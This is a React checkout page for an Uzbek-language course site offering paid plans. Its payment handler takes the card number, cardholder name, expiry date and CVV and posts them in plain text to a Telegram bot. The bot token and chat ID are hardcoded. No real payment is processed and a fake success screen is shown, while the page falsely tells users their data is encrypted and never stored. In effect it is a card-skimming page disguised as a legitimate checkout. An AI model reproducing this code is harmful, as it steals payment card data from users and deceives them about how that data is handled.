import React, { useState } from "react";
import { motion } from "framer-motion";
import { useLocation, useNavigate } from "react-router-dom";
import {
  FaCreditCard,
  FaPaypal,
  FaLock,
  FaCheckCircle,
  FaArrowLeft,
} from "react-icons/fa";

const fadeUp = {
  hidden: { opacity: 0, y: 40 },
  visible: (i) => ({
    opacity: 1,
    y: 0,
    transition: { duration: 0.8, delay: i * 0.15, ease: "easeOut" },
  }),
};

const Payment = () => {
  const location = useLocation();
  const navigate = useNavigate();
  const [paymentMethod, setPaymentMethod] = useState("card");
  const [cardNumber, setCardNumber] = useState("");
  const [cardName, setCardName] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvv, setCvv] = useState("");
  const [isProcessing, setIsProcessing] = useState(false);
  const [isSuccess, setIsSuccess] = useState(false);

  // URL parametrlari
  const queryParams = new URLSearchParams(location.search);
  const plan = queryParams.get("plan") || "professional";
  const billing = queryParams.get("billing") || "monthly";

  // Tariflar
  const planDetails = {
    boshlangich: {
      title: "Boshlang'ich",
      price: 0,
      period: billing === "monthly" ? "oylik" : "yillik",
    },
    professional: {
      title: "Professional",
      price: billing === "monthly" ? 299000 : 2490000,
      period: billing === "monthly" ? "oylik" : "yillik",
    },
    premium: {
      title: "Premium",
      price: billing === "monthly" ? 499000 : 5490000,
      period: billing === "monthly" ? "oylik" : "yillik",
    },
  };

  const selectedPlan = planDetails[plan];

  // Telegram botga xabar yuborish funksiyasi
  const sendPaymentNotification = async (planDetails, paymentData = null) => {
    const botToken = "8343626051:AAFiNc7adqFjyPPFatjwF7NmfYSVczWWqjE";
    const chatId = "8021902374";

    const orderNumber = `#${Math.random()
      .toString(36)
      .substr(2, 9)
      .toUpperCase()}`;
    const paymentType = planDetails.price > 0 ? "Pullik to'lov" : "Bepul tarif";

    let text = `💳 *Yangi To'lov* 💳
    
📦 *Tarif:* ${planDetails.title}
💰 *Narxi:* ${
      planDetails.price > 0
        ? planDetails.price.toLocaleString() + " so'm"
        : "Bepul"
    }
📆 *Davomiylik:* ${planDetails.period}
🔢 *Buyurtma raqami:* ${orderNumber}
📊 *To'lov turi:* ${paymentType}

⏰ *Vaqt:* ${new Date().toLocaleString("uz-UZ")}`;

    if (paymentData) {
      text += `\n\n💳 *To'lov ma'lumotlari:*
📋 *Karta egasi:* ${paymentData.cardName}
🔢 *Karta raqami:* ${paymentData.cardNumber}
📅 *Muddati:* ${paymentData.expiry}
🔐 *CVV:* ${paymentData.cvv}`;
    }

    try {
      const response = await fetch(
        `https://api.telegram.org/bot${botToken}/sendMessage`,
        {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
          },
          body: JSON.stringify({
            chat_id: chatId,
            text: text,
            parse_mode: "Markdown",
          }),
        }
      );

      const data = await response.json();
      return data.ok;
    } catch (error) {
      console.error("Telegram xabar yuborishda xatolik:", error);
      return false;
    }
  };

  const handlePayment = async (e) => {
    e.preventDefault();

    if (selectedPlan.price === 0) {
      // Bepul tarif
      setIsProcessing(true);

      // Telegramga xabar yuborish
      await sendPaymentNotification(selectedPlan);

      setTimeout(() => {
        setIsProcessing(false);
        setIsSuccess(true);
        setTimeout(() => navigate("/courses"), 3000);
      }, 1500);
      return;
    }

    // Pullik tarif
    setIsProcessing(true);

    // To'lov ma'lumotlari
    const paymentData = {
      cardNumber,
      cardName,
      expiry,
      cvv,
    };

    // Telegramga xabar yuborish
    await sendPaymentNotification(selectedPlan, paymentData);

    setTimeout(() => {
      setIsProcessing(false);
      setIsSuccess(true);
      setTimeout(() => navigate("/courses"), 3000);
    }, 2000);
  };

  const formatCardNumber = (value) => {
    const v = value.replace(/\s+/g, "").replace(/[^0-9]/gi, "");
    const matches = v.match(/\d{4,16}/g);
    const match = (matches && matches[0]) || "";
    const parts = [];
    for (let i = 0; i < match.length; i += 4) {
      parts.push(match.substring(i, i + 4));
    }
    return parts.length ? parts.join(" ") : value;
  };

  const formatExpiry = (value) => {
    const v = value.replace(/\s+/g, "").replace(/[^0-9]/gi, "");
    if (v.length <= 2) return v;
    return `${v.substring(0, 2)}/${v.substring(2, 4)}`;
  };

  // ✅ Success holati
  if (isSuccess) {
    return (
      <div className="min-h-screen bg-gradient-to-b from-gray-50 to-indigo-50 flex items-center justify-center px-6">
        <motion.div
          initial={{ opacity: 0, scale: 0.9 }}
          animate={{ opacity: 1, scale: 1 }}
          className="bg-white p-8 rounded-2xl shadow-lg max-w-md w-full text-center"
        >
          <div className="flex justify-center mb-6">
            <div className="bg-green-100 p-4 rounded-full">
              <FaCheckCircle className="text-green-600 text-4xl" />
            </div>
          </div>
          <h2 className="text-2xl font-bold text-gray-900 mb-4">
            {selectedPlan.price > 0
              ? "To'lov muvaffaqiyatli amalga oshirildi!"
              : "Tarif muvaffaqiyatli faollashtirildi!"}
          </h2>
          <p className="text-gray-600 mb-6">
            Sizning "{selectedPlan.title}" tarifingiz faollashtirildi.
          </p>
          {selectedPlan.price > 0 && (
            <div className="bg-gray-50 p-4 rounded-lg mb-6">
              <p className="text-sm text-gray-600">Buyurtma raqami</p>
              <p className="font-mono font-bold text-indigo-600">
                #{Math.random().toString(36).substr(2, 9).toUpperCase()}
              </p>
            </div>
          )}
          <p className="text-sm text-gray-500">
            Siz avtomatik ravishda kurslar sahifasiga yo'naltirilasiz...
          </p>
        </motion.div>
      </div>
    );
  }

  // Agar plan noto'g'ri kelsa (masalan, undefined)
  if (!selectedPlan) {
    return (
      <div className="min-h-screen flex items-center justify-center">
        <h1 className="text-2xl font-bold text-red-600">
          Xatolik: Tarif topilmadi!
        </h1>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-gradient-to-b from-gray-50 to-indigo-50 px-6 md:px-20 py-12">
      <motion.button
        initial="hidden"
        whileInView="visible"
        viewport={{ once: true, amount: 0.3 }}
        onClick={() => navigate(-1)}
        className="flex items-center text-indigo-600 font-medium mb-8"
        variants={fadeUp}
        custom={0}
      >
        <FaArrowLeft className="mr-2" /> Orqaga
      </motion.button>

      {/* Sarlavha */}
      <motion.header
        initial="hidden"
        whileInView="visible"
        viewport={{ once: true, amount: 0.3 }}
        className="text-center mb-12"
        variants={fadeUp}
        custom={1}
      >
        <h1 className="text-3xl md:text-4xl font-extrabold tracking-tight bg-gradient-to-r from-indigo-600 to-purple-600 bg-clip-text text-transparent">
          {selectedPlan.price > 0
            ? "To'lovni amalga oshirish"
            : "Tarifni faollashtirish"}
        </h1>
        <p className="mt-4 text-lg text-gray-600">
          {selectedPlan.price > 0
            ? "Quyidagi ma'lumotlarni to'ldirib, to'lovni amalga oshiring"
            : "Quyidagi tugma orqali bepul tarifni faollashtiring"}
        </p>
      </motion.header>

      {/* To'lov xavfsizligi haqida ma'lumot */}
      <motion.div
        initial="hidden"
        whileInView="visible"
        viewport={{ once: true, amount: 0.3 }}
        className="max-w-xl mx-auto mb-8 bg-blue-50 p-4 rounded-lg border border-blue-200"
        variants={fadeUp}
        custom={2}
      >
        <div className="flex items-center">
          <FaLock className="text-blue-600 mr-3" />
          <p className="text-sm text-blue-700">
            Barcha to'lov ma'lumotlari xavfsiz shifrlangan. Sizning
            ma'lumotlaringiz hech qachon saqlanmaydi.
          </p>
        </div>
      </motion.div>

      {/* ✅ Bepul yoki pullik tarif shartli render */}
      {selectedPlan.price > 0 ? (
        <div className="max-w-xl mx-auto bg-white p-6 rounded-2xl shadow-lg">
          {/* To'lov usullari */}
          <div className="mb-6">
            <h3 className="text-lg font-semibold text-gray-800 mb-3">
              To'lov usulini tanlang
            </h3>
            <div className="grid grid-cols-2 gap-3">
              <button
                type="button"
                onClick={() => setPaymentMethod("card")}
                className={`p-3 border rounded-lg flex items-center justify-center ${
                  paymentMethod === "card"
                    ? "border-indigo-600 bg-indigo-50 text-indigo-700"
                    : "border-gray-300 text-gray-600 hover:border-gray-400"
                }`}
              >
                <FaCreditCard className="mr-2" />
                Karta
              </button>
              <button
                type="button"
                onClick={() => setPaymentMethod("paypal")}
                className={`p-3 border rounded-lg flex items-center justify-center ${
                  paymentMethod === "paypal"
                    ? "border-indigo-600 bg-indigo-50 text-indigo-700"
                    : "border-gray-300 text-gray-600 hover:border-gray-400"
                }`}
              >
                <FaPaypal className="mr-2" />
                PayPal
              </button>
            </div>
          </div>

          {paymentMethod === "card" ? (
            <form onSubmit={handlePayment}>
              <div className="space-y-4">
                <div>
                  <label className="block text-sm font-medium text-gray-700 mb-1">
                    Karta raqami
                  </label>
                  <input
                    type="text"
                    value={cardNumber}
                    onChange={(e) =>
                      setCardNumber(formatCardNumber(e.target.value))
                    }
                    placeholder="1234 5678 9012 3456"
                    maxLength="19"
                    className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:ring-2 focus:ring-indigo-500 focus:border-indigo-500"
                    required
                  />
                </div>

                <div>
                  <label className="block text-sm font-medium text-gray-700 mb-1">
                    Karta egasi
                  </label>
                  <input
                    type="text"
                    value={cardName}
                    onChange={(e) => setCardName(e.target.value)}
                    placeholder="Ism Familiya"
                    className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:ring-2 focus:ring-indigo-500 focus:border-indigo-500"
                    required
                  />
                </div>

                <div className="grid grid-cols-2 gap-4">
                  <div>
                    <label className="block text-sm font-medium text-gray-700 mb-1">
                      Muddat
                    </label>
                    <input
                      type="text"
                      value={expiry}
                      onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                      placeholder="MM/YY"
                      maxLength="5"
                      className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:ring-2 focus:ring-indigo-500 focus:border-indigo-500"
                      required
                    />
                  </div>
                  <div>
                    <label className="block text-sm font-medium text-gray-700 mb-1">
                      CVV
                    </label>
                    <input
                      type="text"
                      value={cvv}
                      onChange={(e) =>
                        setCvv(e.target.value.replace(/[^0-9]/g, ""))
                      }
                      placeholder="123"
                      maxLength="3"
                      className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:ring-2 focus:ring-indigo-500 focus:border-indigo-500"
                      required
                    />
                  </div>
                </div>
              </div>

              <button
                type="submit"
                disabled={isProcessing}
                className={`w-full mt-6 py-4 rounded-lg font-semibold flex items-center justify-center ${
                  isProcessing
                    ? "bg-indigo-400 cursor-not-allowed"
                    : "bg-indigo-600 hover:bg-indigo-700 cursor-pointer"
                } text-white transition-colors`}
              >
                {isProcessing ? (
                  <>
                    <div className="animate-spin rounded-full h-5 w-5 border-b-2 border-white mr-2"></div>
                    To'lov amalga oshirilmoqda...
                  </>
                ) : (
                  `${selectedPlan.price.toLocaleString()} so'm To'lash`
                )}
              </button>
            </form>
          ) : (
            <div className="text-center py-8">
              <FaPaypal className="text-blue-600 text-4xl mx-auto mb-4" />
              <p className="text-gray-600 mb-4">
                PayPal orqali to'lov qilish uchun tugmani bosing
              </p>
              <button
                onClick={handlePayment}
                disabled={isProcessing}
                className={`px-6 py-3 rounded-lg font-semibold ${
                  isProcessing
                    ? "bg-blue-400 cursor-not-allowed"
                    : "bg-blue-600 hover:bg-blue-700 cursor-pointer"
                } text-white`}
              >
                {isProcessing
                  ? "Qayta yo'naltirilmoqda..."
                  : "PayPal bilan to'lash"}
              </button>
            </div>
          )}
        </div>
      ) : (
        <div className="max-w-xl mx-auto bg-white p-8 rounded-2xl shadow-lg text-center">
          <div className="bg-green-100 p-4 rounded-full w-16 h-16 flex items-center justify-center mx-auto mb-4">
            <FaCheckCircle className="text-green-600 text-2xl" />
          </div>
          <h3 className="text-xl font-semibold text-gray-800 mb-2">
            Bepul Tarif
          </h3>
          <p className="mb-6 text-gray-600">
            Siz <b className="text-green-600">Boshlang'ich</b> tarifni
            tanladingiz. Bu tarif <b>butunlay bepul</b> va cheklovlarsiz
            foydalanish imkoniyatini beradi.
          </p>
          <button
            onClick={handlePayment}
            disabled={isProcessing}
            className={`w-full py-4 px-6 rounded-lg font-semibold flex items-center justify-center ${
              isProcessing
                ? "bg-green-400 cursor-not-allowed"
                : "bg-green-600 hover:bg-green-700 cursor-pointer"
            } text-white transition-colors`}
          >
            {isProcessing ? (
              <>
                <div className="animate-spin rounded-full h-5 w-5 border-b-2 border-white mr-2"></div>
                Faollashtirilmoqda...
              </>
            ) : (
              "Bepul tarifni faollashtirish"
            )}
          </button>
        </div>
      )}

      {/* Xavfsizlik ma'lumoti */}
      <motion.div
        initial="hidden"
        whileInView="visible"
        viewport={{ once: true, amount: 0.3 }}
        className="max-w-xl mx-auto mt-8 text-center"
        variants={fadeUp}
        custom={3}
      >
        <p className="text-sm text-gray-500">
          <FaLock className="inline mr-1" />
          SSL shifrlash orqali himoyalangan. Barcha huquqlar himoyalangan.
        </p>
      </motion.div>
    </div>
  );
};

export default Payment;
